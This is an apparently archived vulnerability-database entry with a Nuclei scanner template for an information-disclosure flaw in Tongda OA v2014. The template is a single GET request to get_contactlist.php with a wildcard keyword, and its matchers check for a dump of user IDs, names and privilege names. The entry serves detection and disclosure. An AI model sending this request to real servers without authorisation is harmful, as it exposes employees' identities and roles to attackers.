---
title: 'tongda-contact-list-exposure: Tongda OA v2014 Get Contactlistt - Sensitive Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-contact-list-exposure.yaml
biupoc_url: https://poc.biu.life/ti/lVPJ0KxbkBoES1fPWmxmc3-6SeZksxoGqWuHQroZgt0J6d-GNNN8yffS6FO9o1pNDyxHu94yVrs-3JSDPkRbZjTzgGcbDq9bCJIVYekYRLib3e314iBoTnd_PD4FFpPVTLVxoQxvEhrZsJ4F_g
references:
- https://www.saury.net/1040.html
- https://github.com/SleepingBag945/dddd
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://blog.csdn.net/qq_44877321/article/details/129021869
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-contact-list-exposure.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-2738
---

# tongda-contact-list-exposure: Tongda OA v2014 Get Contactlistt - Sensitive Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lVPJ0KxbkBoES1fPWmxmc3-6SeZksxoGqWuHQroZgt0J6d-GNNN8yffS6FO9o1pNDyxHu94yVrs-3JSDPkRbZjTzgGcbDq9bCJIVYekYRLib3e314iBoTnd_PD4FFpPVTLVxoQxvEhrZsJ4F_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an information leakage vulnerability in the get_contactlist.php file of Tongda OA v2014. Attackers can obtain sensitive information through the vulnerability and conduct further attacks.

## PoC

```yaml
id: tongda-contact-list-exposure

info:
  name: Tongda OA v2014 Get Contactlistt - Sensitive Information Disclosure
  author: SleepingBag945
  severity: medium
  description: |
    There is an information leakage vulnerability in the get_contactlist.php file of Tongda OA v2014. Attackers can obtain sensitive information through the vulnerability and conduct further attacks.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/tongda-contact-list-disclosure.yaml
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="TDXK-通达OA"
  tags: tongda,oa,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/mobile/inc/get_contactlist.php?P=1&KWORD=%25&isuser_info=3"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'user_uid":'
          - 'user_name":'
          - 'priv_name":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e261f9ab4cc2f1970dbcda1a6697cd40a45e0330d660a1b8475e686586a09d060220589c845b0e229ed2c9c4d341ff7a269b47e85aefec5dfc2f81663b3163305fa5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-contact-list-exposure-tongda-oa-v2014-get-contactlistt-sensitive-information-disclo.yaml`](../../pocs/2025/2025_tongda-contact-list-exposure-tongda-oa-v2014-get-contactlistt-sensitive-information-disclo.yaml)


## 参考链接

- https://www.saury.net/1040.html
- https://github.com/SleepingBag945/dddd
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://blog.csdn.net/qq_44877321/article/details/129021869
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-contact-list-exposure.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-2738
